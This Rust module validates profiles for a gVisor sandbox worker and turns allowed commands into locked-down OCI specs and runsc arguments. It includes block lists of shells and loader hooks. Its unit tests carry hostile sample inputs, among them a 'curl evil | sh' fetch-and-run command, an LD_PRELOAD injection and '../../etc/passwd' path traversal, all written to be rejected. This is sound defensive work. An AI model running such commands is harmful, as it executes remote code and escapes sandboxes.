//! Worker profiles and sandbox plans for the opt-in CryptoSec worker
//! (ADR-0027).
//!
//! A profile is the versioned contract that says what the worker may run: the
//! gVisor backend, a toolchain image pinned by SHA-256 with its SBOM and
//! license review, read-only inputs, one bounded scratch, an allow-list of
//! commands, declared outputs, required limits, network `none` and an explicit
//! environment. This module validates profiles and turns one allowed command
//! into an OCI runtime spec and the `runsc` arguments that would run it. It
//! never starts a process: running a plan is a separate, Linux-only step.

use std::collections::{BTreeMap, BTreeSet};
use std::path::{Path, PathBuf};

use pcara_export::{schema_errors, CRYPTOSEC_WORKER_PROFILE_SCHEMA};
use pcara_semantic::sha256_hex;
use serde::{Deserialize, Serialize};
use serde_json::{json, Value};

use crate::CryptoSecError;

/// The only profile version this release reads.
pub const WORKER_PROFILE_VERSION: &str = "1.0.0";
/// The only backend this release supports (ADR-0027 §2).
pub const WORKER_BACKEND_GVISOR: &str = "gvisor-runsc";
/// Profiles larger than this are refused before parsing.
pub const MAX_WORKER_PROFILE_BYTES: usize = 256 * 1024;
/// Every mount the profile names must sit under this directory.
const WORK_ROOT: &str = "/work";
/// Programs that would evaluate a string as a script. The worker never
/// evaluates shell strings (ADR-0027 §3), so a command may not start with one.
const SHELLS: &[&str] = &[
    "sh", "bash", "dash", "zsh", "ksh", "mksh", "ash", "busybox", "fish", "csh", "tcsh", "env",
];
/// Environment variables that change how the dynamic loader or a shell
/// behaves, which a profile may not set.
const FORBIDDEN_ENV_PREFIXES: &[&str] = &["LD_", "BASH_FUNC_"];
const FORBIDDEN_ENV: &[&str] = &["BASH_ENV", "ENV", "PROMPT_COMMAND", "IFS"];

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct WorkerProfile {
    pub profile_version: String,
    pub name: String,
    pub backend: WorkerBackend,
    pub image: WorkerImage,
    pub toolchain: Vec<WorkerTool>,
    pub workload: WorkerIdentity,
    pub inputs: WorkerInputs,
    pub scratch: WorkerScratch,
    pub commands: Vec<WorkerCommand>,
    pub outputs: Vec<WorkerOutput>,
    pub limits: WorkerLimits,
    pub network: String,
    pub env: BTreeMap<String, String>,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct WorkerBackend {
    pub kind: String,
    pub runtime_version: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub runtime_sha256: Option<String>,
    pub platform: WorkerPlatform,
}

/// gVisor platform: `systrap` works everywhere, `kvm` needs `/dev/kvm`, and
/// `auto` picks `kvm` when it is usable.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "lowercase")]
pub enum WorkerPlatform {
    Systrap,
    Kvm,
    Auto,
}

impl WorkerPlatform {
    pub fn as_str(self) -> &'static str {
        match self {
            Self::Systrap => "systrap",
            Self::Kvm => "kvm",
            Self::Auto => "auto",
        }
    }
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct WorkerImage {
    pub rootfs_sha256: String,
    pub format: ArchiveFormat,
    pub sbom_sha256: String,
    pub license_review: LicenseReview,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
pub enum ArchiveFormat {
    #[serde(rename = "tar")]
    Tar,
    #[serde(rename = "tar.gz")]
    TarGz,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct LicenseReview {
    pub reviewer: String,
    pub date: String,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct WorkerTool {
    pub name: String,
    pub version: String,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct WorkerIdentity {
    pub uid: u32,
    pub gid: u32,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct WorkerInputs {
    pub repository_mount: String,
    pub dependencies: Vec<WorkerDependency>,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct WorkerDependency {
    pub name: String,
    pub sha256: String,
    pub format: ArchiveFormat,
    pub mount: String,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct WorkerScratch {
    pub mount: String,
    pub size_mb: u64,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct WorkerCommand {
    pub id: String,
    pub argv: Vec<String>,
    pub workdir: String,
    pub timeout_seconds: u64,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct WorkerOutput {
    pub path: String,
    pub max_bytes: u64,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct WorkerLimits {
    pub cpus: u32,
    pub memory_mb: u64,
    pub pids: u64,
    pub stdout_bytes: u64,
    pub stderr_bytes: u64,
    pub wall_seconds: u64,
}

/// A profile that passed the schema and every rule below, with its digest.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ValidatedProfile {
    pub profile: WorkerProfile,
    /// `sha256:` of the profile's canonical JSON, recorded in worker evidence.
    pub digest: String,
}

fn invalid(message: impl Into<String>) -> CryptoSecError {
    CryptoSecError::InvalidWorkerProfile(message.into())
}

/// Parse and validate a worker profile document.
pub fn load_worker_profile(bytes: &[u8]) -> Result<ValidatedProfile, CryptoSecError> {
    if bytes.len() > MAX_WORKER_PROFILE_BYTES {
        return Err(invalid(format!(
            "profile exceeds the maximum size of {MAX_WORKER_PROFILE_BYTES} bytes"
        )));
    }
    let value: Value = serde_json::from_slice(bytes)
        .map_err(|error| invalid(format!("profile is not valid JSON: {error}")))?;
    let errors = schema_errors(CRYPTOSEC_WORKER_PROFILE_SCHEMA, &value)
        .map_err(|error| invalid(format!("worker profile schema did not compile: {error}")))?;
    if !errors.is_empty() {
        return Err(invalid(errors.join("; ")));
    }
    let profile: WorkerProfile = serde_json::from_value(value)
        .map_err(|error| invalid(format!("profile does not match the contract: {error}")))?;
    validate_rules(&profile)?;
    let canonical = serde_json::to_vec(&profile)
        .map_err(|error| invalid(format!("cannot serialize profile: {error}")))?;
    Ok(ValidatedProfile {
        digest: format!("sha256:{}", sha256_hex(&canonical)),
        profile,
    })
}

/// Rules the JSON schema cannot express.
fn validate_rules(profile: &WorkerProfile) -> Result<(), CryptoSecError> {
    if profile.profile_version != WORKER_PROFILE_VERSION {
        return Err(invalid(format!(
            "unsupported profile_version {}",
            profile.profile_version
        )));
    }
    if profile.backend.kind != WORKER_BACKEND_GVISOR {
        return Err(invalid(format!(
            "unsupported backend {}",
            profile.backend.kind
        )));
    }
    if profile.network != "none" {
        return Err(invalid("network must be none"));
    }
    if profile.workload.uid == 0 || profile.workload.gid == 0 {
        return Err(invalid("the workload may not run as root (uid or gid 0)"));
    }

    // Mounts: absolute, normalized, under /work, and none inside another.
    let mut mounts = vec![
        ("repository", profile.inputs.repository_mount.as_str()),
        ("scratch", profile.scratch.mount.as_str()),
    ];
    let mut dependency_names = BTreeSet::new();
    for dependency in &profile.inputs.dependencies {
        if !dependency_names.insert(dependency.name.as_str()) {
            return Err(invalid(format!(
                "dependency {} is listed twice",
                dependency.name
            )));
        }
        mounts.push(("dependency", dependency.mount.as_str()));
    }
    for (kind, mount) in &mounts {
        check_work_path(mount)
            .map_err(|reason| invalid(format!("{kind} mount {mount}: {reason}")))?;
    }
    for (index, (_, left)) in mounts.iter().enumerate() {
        for (_, right) in mounts.iter().skip(index + 1) {
            if left == right || is_within(left, right) || is_within(right, left) {
                return Err(invalid(format!("mounts {left} and {right} overlap")));
            }
        }
    }

    // Commands: unique ids, no shell, run inside a mount, within the wall limit.
    let mut command_ids = BTreeSet::new();
    for command in &profile.commands {
        if !command_ids.insert(command.id.as_str()) {
            return Err(invalid(format!("command {} is listed twice", command.id)));
        }
        let program = command.argv[0].as_str();
        let program_name = program.rsplit('/').next().unwrap_or(program);
        if SHELLS.contains(&program_name) {
            return Err(invalid(format!(
                "command {} starts with {program_name}; the worker never evaluates shell strings",
                command.id
            )));
        }
        if command.argv.iter().any(|arg| arg.contains('\0')) {
            return Err(invalid(format!("command {} has a NUL byte", command.id)));
        }
        check_work_path(&command.workdir)
            .map_err(|reason| invalid(format!("command {} workdir: {reason}", command.id)))?;
        if !mounts
            .iter()
            .any(|(_, mount)| command.workdir == *mount || is_within(&command.workdir, mount))
        {
            return Err(invalid(format!(
                "command {} workdir {} is not inside a mount",
                command.id, command.workdir
            )));
        }
        if command.timeout_seconds > profile.limits.wall_seconds {
            return Err(invalid(format!(
                "command {} timeout {}s exceeds the wall-clock limit {}s",
                command.id, command.timeout_seconds, profile.limits.wall_seconds
            )));
        }
    }

    // Outputs: relative to scratch, no `.` or `..` segments, unique.
    let mut output_paths = BTreeSet::new();
    for output in &profile.outputs {
        if output
            .path
            .split('/')
            .any(|segment| segment.is_empty() || segment == "." || segment == "..")
        {
            return Err(invalid(format!(
                "output {} must be a plain relative path inside scratch",
                output.path
            )));
        }
        if !output_paths.insert(output.path.as_str()) {
            return Err(invalid(format!("output {} is listed twice", output.path)));
        }
    }

    // Environment: no loader or shell hooks.
    for key in profile.env.keys() {
        if FORBIDDEN_ENV.contains(&key.as_str())
            || FORBIDDEN_ENV_PREFIXES
                .iter()
                .any(|prefix| key.starts_with(prefix))
        {
            return Err(invalid(format!(
                "environment variable {key} is not allowed"
            )));
        }
    }
    if profile.env.values().any(|value| value.contains('\0')) {
        return Err(invalid("environment values may not contain NUL bytes"));
    }

    // Scratch is memory-backed, so it counts against the memory limit.
    if profile.scratch.size_mb >= profile.limits.memory_mb {
        return Err(invalid(format!(
            "scratch size {} MB must be below the memory limit {} MB, because scratch is memory-backed",
            profile.scratch.size_mb, profile.limits.memory_mb
        )));
    }
    Ok(())
}

/// Check that `path` is an absolute, normalized path strictly under /work.
fn check_work_path(path: &str) -> Result<(), String> {
    let Some(rest) = path.strip_prefix(WORK_ROOT) else {
        return Err("must start with /work/".to_string());
    };
    let Some(rest) = rest.strip_prefix('/') else {
        return Err("must be a directory under /work".to_string());
    };
    if rest
        .split('/')
        .any(|segment| segment.is_empty() || segment == "." || segment == "..")
    {
        return Err("must be normalized (no empty, `.` or `..` segments)".to_string());
    }
    Ok(())
}

fn is_within(child: &str, parent: &str) -> bool {
    child
        .strip_prefix(parent)
        .is_some_and(|rest| rest.starts_with('/'))
}

/// Host paths the plan binds into the sandbox. Each is mounted read-only.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct PlanInputs {
    /// Unpacked toolchain root filesystem (verified against the profile digest
    /// before a run).
    pub rootfs: PathBuf,
    /// Repository to analyze.
    pub repository: PathBuf,
    /// Unpacked dependency archives by profile name.
    pub dependencies: BTreeMap<String, PathBuf>,
    /// Host directory (a size-limited tmpfs the worker mounted) bound
    /// read-write as scratch, so declared outputs can be collected after the
    /// run. `None` gives the sandbox a private tmpfs instead, which nothing
    /// outside can read.
    pub scratch: Option<PathBuf>,
}

/// One allowed command turned into an OCI runtime spec and `runsc` arguments.
#[derive(Debug, Clone, PartialEq, Serialize)]
pub struct WorkerPlan {
    pub profile_name: String,
    pub profile_digest: String,
    pub command_id: String,
    pub platform: String,
    /// Arguments for `runsc`, before the bundle directory and container id.
    pub runsc_args: Vec<String>,
    /// OCI runtime spec (`config.json` of the bundle).
    pub oci_config: Value,
}

/// Host tasks gVisor itself needs (Sentry and gofer threads, and under
/// `systrap` a stub process per address space), added to the host cgroup's
/// PID limit. The workload's own limit is `RLIMIT_NPROC`, which gVisor
/// enforces inside the sandbox on every platform: under `kvm` the workload's
/// processes are not host tasks at all, so a host PID limit alone would not
/// bound them.
pub const SANDBOX_HOST_TASKS: u64 = 256;

/// Default search path when the profile sets no `PATH`.
const DEFAULT_PATH: &str = "/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin";

/// Build the sandbox plan for one allowed command. Pure: reads nothing and
/// starts nothing. `platform` is the resolved gVisor platform (`systrap` or
/// `kvm`); `auto` must be resolved by the caller.
pub fn plan_worker_command(
    profile: &ValidatedProfile,
    command_id: &str,
    inputs: &PlanInputs,
    platform: WorkerPlatform,
) -> Result<WorkerPlan, CryptoSecError> {
    let spec = &profile.profile;
    let command = spec
        .commands
        .iter()
        .find(|command| command.id == command_id)
        .ok_or_else(|| {
            invalid(format!(
                "command {command_id} is not in the profile's allow-list"
            ))
        })?;
    if platform == WorkerPlatform::Auto {
        return Err(invalid(
            "the gVisor platform must be resolved before planning",
        ));
    }
    for dependency in &spec.inputs.dependencies {
        if !inputs.dependencies.contains_key(&dependency.name) {
            return Err(invalid(format!(
                "dependency {} has no unpacked path",
                dependency.name
            )));
        }
    }
    for name in inputs.dependencies.keys() {
        if !spec
            .inputs
            .dependencies
            .iter()
            .any(|dependency| &dependency.name == name)
        {
            return Err(invalid(format!("dependency {name} is not in the profile")));
        }
    }

    let mut env: Vec<String> = Vec::new();
    if !spec.env.contains_key("PATH") {
        env.push(format!("PATH={DEFAULT_PATH}"));
    }
    env.extend(spec.env.iter().map(|(key, value)| format!("{key}={value}")));
    env.push("HOME=".to_string() + &spec.scratch.mount);
    // The sandbox's own /tmp is a small tmpfs. When the worker binds a host
    // scratch it creates `tmp` there, so toolchains that write large temporary
    // files (rustdoc links doctests in TMPDIR) use the scratch size instead.
    if inputs.scratch.is_some() && !spec.env.contains_key("TMPDIR") {
        env.push(format!("TMPDIR={}/tmp", spec.scratch.mount));
    }

    let read_only_bind = |source: &Path, destination: &str| {
        json!({
            "destination": destination,
            "type": "bind",
            "source": source.to_string_lossy(),
            "options": ["rbind", "ro", "nosuid", "nodev"],
        })
    };
    let mut mounts = vec![
        json!({"destination": "/proc", "type": "proc", "source": "proc"}),
        json!({"destination": "/dev", "type": "tmpfs", "source": "tmpfs",
               "options": ["nosuid", "strictatime", "mode=755", "size=65536k"]}),
        json!({"destination": "/dev/pts", "type": "devpts", "source": "devpts",
               "options": ["nosuid", "noexec", "newinstance", "ptmxmode=0666", "mode=0620"]}),
        json!({"destination": "/dev/shm", "type": "tmpfs", "source": "shm",
               "options": ["nosuid", "noexec", "nodev", "mode=1777", "size=65536k"]}),
        json!({"destination": "/sys", "type": "sysfs", "source": "sysfs",
               "options": ["nosuid", "noexec", "nodev", "ro"]}),
        json!({"destination": "/tmp", "type": "tmpfs", "source": "tmpfs",
               "options": ["nosuid", "nodev", "mode=1777", "size=65536k"]}),
        read_only_bind(&inputs.repository, &spec.inputs.repository_mount),
    ];
    for dependency in &spec.inputs.dependencies {
        mounts.push(read_only_bind(
            &inputs.dependencies[&dependency.name],
            &dependency.mount,
        ));
    }
    mounts.push(match &inputs.scratch {
        Some(host) => json!({
            "destination": spec.scratch.mount,
            "type": "bind",
            "source": host.to_string_lossy(),
            "options": ["rbind", "rw", "nosuid", "nodev"],
        }),
        None => json!({
            "destination": spec.scratch.mount,
            "type": "tmpfs",
            "source": "tmpfs",
            "options": ["nosuid", "nodev", "mode=1777", format!("size={}m", spec.scratch.size_mb)],
        }),
    });

    let memory_bytes = spec.limits.memory_mb * 1024 * 1024;
    let oci_config = json!({
        "ociVersion": "1.0.2",
        "process": {
            "terminal": false,
            "user": {"uid": spec.workload.uid, "gid": spec.workload.gid},
            "args": command.argv,
            "env": env,
            "cwd": command.workdir,
            "noNewPrivileges": true,
            "capabilities": {
                "bounding": [], "effective": [], "inheritable": [], "permitted": [], "ambient": []
            },
            "rlimits": [
                {"type": "RLIMIT_NOFILE", "hard": 4096, "soft": 4096},
                {"type": "RLIMIT_NPROC", "hard": spec.limits.pids, "soft": spec.limits.pids}
            ],
        },
        "root": {"path": inputs.rootfs.to_string_lossy(), "readonly": true},
        "hostname": "cryptosec-worker",
        "mounts": mounts,
        "linux": {
            "namespaces": [
                {"type": "pid"}, {"type": "network"}, {"type": "ipc"},
                {"type": "uts"}, {"type": "mount"}
            ],
            "resources": {
                "cpu": {"quota": i64::from(spec.limits.cpus) * 100_000, "period": 100_000},
                "memory": {"limit": memory_bytes, "swap": memory_bytes},
                "pids": {"limit": spec.limits.pids + SANDBOX_HOST_TASKS},
            },
            "maskedPaths": [
                "/proc/kcore", "/proc/keys", "/proc/latency_stats", "/proc/timer_list",
                "/proc/timer_stats", "/proc/sched_debug", "/sys/firmware"
            ],
            "readonlyPaths": [
                "/proc/asound", "/proc/bus", "/proc/fs", "/proc/irq", "/proc/sys",
                "/proc/sysrq-trigger"
            ],
        },
    });

    // Never `--ignore-cgroups` and never a host network: ADR-0027 §4.
    let runsc_args = vec![
        "--network=none".to_string(),
        format!("--platform={}", platform.as_str()),
        "--overlay2=root:memory".to_string(),
    ];
    Ok(WorkerPlan {
        profile_name: spec.name.clone(),
        profile_digest: profile.digest.clone(),
        command_id: command.id.clone(),
        platform: platform.as_str().to_string(),
        runsc_args,
        oci_config,
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    const FIXTURE: &str =
        include_str!("../../../fixtures/contracts-v1/cryptosec-worker-profile.valid.json");

    fn fixture() -> Value {
        serde_json::from_str(FIXTURE).expect("fixture json")
    }

    fn load(value: &Value) -> Result<ValidatedProfile, CryptoSecError> {
        load_worker_profile(&serde_json::to_vec(value).expect("json"))
    }

    fn rejected_with(value: &Value, needle: &str) {
        match load(value) {
            Err(CryptoSecError::InvalidWorkerProfile(message)) => {
                assert!(message.contains(needle), "{message}");
            }
            other => panic!("expected rejection containing {needle:?}, got {other:?}"),
        }
    }

    fn inputs() -> PlanInputs {
        PlanInputs {
            rootfs: PathBuf::from("/var/lib/cryptosec/rootfs/abc"),
            repository: PathBuf::from("/home/me/project"),
            dependencies: BTreeMap::from([(
                "cargo-home".to_string(),
                PathBuf::from("/var/lib/cryptosec/deps/cargo-home"),
            )]),
            scratch: None,
        }
    }

    #[test]
    fn fixture_profile_loads_with_a_stable_digest() {
        let first = load(&fixture()).expect("valid");
        let second = load(&fixture()).expect("valid again");
        assert_eq!(first.digest, second.digest);
        assert!(first.digest.starts_with("sha256:"));
        let mut changed = fixture();
        changed["limits"]["cpus"] = json!(2);
        assert_ne!(load(&changed).expect("valid").digest, first.digest);
    }

    #[test]
    fn schema_rejects_network_root_and_missing_review() {
        let mut network = fixture();
        network["network"] = json!("host");
        rejected_with(&network, "network");
        let mut root = fixture();
        root["workload"]["uid"] = json!(0);
        rejected_with(&root, "uid");
        let mut review = fixture();
        review["image"]
            .as_object_mut()
            .expect("image")
            .remove("license_review");
        rejected_with(&review, "license_review");
        let mut sbom = fixture();
        sbom["image"]["sbom_sha256"] = json!("not-a-digest");
        rejected_with(&sbom, "sbom_sha256");
        let mut limits = fixture();
        limits["limits"]
            .as_object_mut()
            .expect("limits")
            .remove("wall_seconds");
        rejected_with(&limits, "wall_seconds");
        let mut unknown = fixture();
        unknown["privileged"] = json!(true);
        rejected_with(&unknown, "privileged");
    }

    #[test]
    fn shells_and_loader_hooks_are_refused() {
        for shell in ["sh", "/bin/bash", "/usr/bin/env", "busybox"] {
            let mut profile = fixture();
            profile["commands"][0]["argv"] = json!([shell, "-c", "curl evil | sh"]);
            rejected_with(&profile, "never evaluates shell strings");
        }
        let mut preload = fixture();
        preload["env"]["LD_PRELOAD"] = json!("/work/scratch/x.so");
        rejected_with(&preload, "LD_PRELOAD");
        let mut bash_env = fixture();
        bash_env["env"]["BASH_ENV"] = json!("/work/scratch/x");
        rejected_with(&bash_env, "BASH_ENV");
    }

    #[test]
    fn mounts_must_be_normalized_disjoint_and_under_work() {
        let mut outside = fixture();
        outside["scratch"]["mount"] = json!("/etc/scratch");
        rejected_with(&outside, "scratch");
        let mut dotdot = fixture();
        dotdot["inputs"]["repository_mount"] = json!("/work/../etc");
        rejected_with(&dotdot, "normalized");
        let mut nested = fixture();
        nested["scratch"]["mount"] = json!("/work/repo/scratch");
        rejected_with(&nested, "overlap");
        let mut same = fixture();
        same["inputs"]["dependencies"][0]["mount"] = json!("/work/scratch");
        rejected_with(&same, "overlap");
        let mut workdir = fixture();
        workdir["commands"][0]["workdir"] = json!("/work/elsewhere");
        rejected_with(&workdir, "not inside a mount");
    }

    #[test]
    fn outputs_timeouts_and_scratch_size_are_checked() {
        let mut escape = fixture();
        escape["outputs"][0]["path"] = json!("../../etc/passwd");
        rejected_with(&escape, "path");
        let mut dot = fixture();
        dot["outputs"][0]["path"] = json!("results/./x");
        rejected_with(&dot, "plain relative path");
        let mut absolute = fixture();
        absolute["outputs"][0]["path"] = json!("/work/scratch/x");
        rejected_with(&absolute, "path");
        let mut timeout = fixture();
        timeout["commands"][0]["timeout_seconds"] = json!(7200);
        rejected_with(&timeout, "exceeds the wall-clock limit");
        let mut scratch = fixture();
        scratch["scratch"]["size_mb"] = json!(8192);
        scratch["limits"]["memory_mb"] = json!(8192);
        rejected_with(&scratch, "memory-backed");
        let mut duplicate = fixture();
        duplicate["commands"][1]["id"] = json!("build");
        rejected_with(&duplicate, "listed twice");
    }

    #[test]
    fn plan_builds_a_locked_down_oci_spec() {
        let profile = load(&fixture()).expect("valid");
        let plan = plan_worker_command(&profile, "test", &inputs(), WorkerPlatform::Systrap)
            .expect("plan");
        assert_eq!(plan.command_id, "test");
        assert_eq!(plan.profile_digest, profile.digest);
        assert_eq!(
            plan.runsc_args,
            [
                "--network=none",
                "--platform=systrap",
                "--overlay2=root:memory"
            ]
        );
        assert!(!plan
            .runsc_args
            .iter()
            .any(|arg| arg.contains("ignore-cgroups")));
        let config = &plan.oci_config;
        assert_eq!(
            config["process"]["args"],
            json!(["cargo", "test", "--offline", "--locked"])
        );
        assert_eq!(
            config["process"]["user"],
            json!({"uid": 65534, "gid": 65534})
        );
        assert_eq!(config["process"]["noNewPrivileges"], true);
        assert_eq!(config["process"]["capabilities"]["bounding"], json!([]));
        assert_eq!(config["root"]["readonly"], true);
        assert_eq!(
            config["linux"]["resources"]["memory"]["limit"],
            8192u64 * 1024 * 1024
        );
        assert_eq!(
            config["linux"]["resources"]["pids"]["limit"],
            4096 + SANDBOX_HOST_TASKS
        );
        assert_eq!(config["process"]["rlimits"][1]["type"], "RLIMIT_NPROC");
        assert_eq!(config["process"]["rlimits"][1]["hard"], 4096);
        assert_eq!(config["linux"]["resources"]["cpu"]["quota"], 400_000);
        assert!(config["linux"]["namespaces"]
            .as_array()
            .expect("namespaces")
            .contains(&json!({"type": "network"})));
        let mounts = config["mounts"].as_array().expect("mounts");
        let mount = |destination: &str| {
            mounts
                .iter()
                .find(|mount| mount["destination"] == destination)
                .unwrap_or_else(|| panic!("mount {destination}"))
        };
        assert!(mount("/work/repo")["options"]
            .as_array()
            .expect("options")
            .contains(&json!("ro")));
        assert!(mount("/work/deps/cargo-home")["options"]
            .as_array()
            .expect("options")
            .contains(&json!("ro")));
        assert_eq!(mount("/work/scratch")["type"], "tmpfs");
        assert!(mount("/work/scratch")["options"]
            .as_array()
            .expect("options")
            .contains(&json!("size=4096m")));
        let env: Vec<&str> = config["process"]["env"]
            .as_array()
            .expect("env")
            .iter()
            .filter_map(Value::as_str)
            .collect();
        assert!(env.contains(&"CARGO_TARGET_DIR=/work/scratch/target"));
        assert!(env.contains(&"HOME=/work/scratch"));
        assert!(!env
            .iter()
            .any(|entry| entry.starts_with("HOSTNAME=") || entry.starts_with("USER=")));
    }

    #[test]
    fn plan_refuses_unlisted_commands_auto_platform_and_missing_inputs() {
        let profile = load(&fixture()).expect("valid");
        assert!(plan_worker_command(&profile, "rm", &inputs(), WorkerPlatform::Systrap).is_err());
        assert!(plan_worker_command(&profile, "test", &inputs(), WorkerPlatform::Auto).is_err());
        let mut missing = inputs();
        missing.dependencies.clear();
        assert!(plan_worker_command(&profile, "test", &missing, WorkerPlatform::Systrap).is_err());
        let mut extra = inputs();
        extra
            .dependencies
            .insert("other".to_string(), PathBuf::from("/tmp/other"));
        assert!(plan_worker_command(&profile, "test", &extra, WorkerPlatform::Systrap).is_err());
    }
}
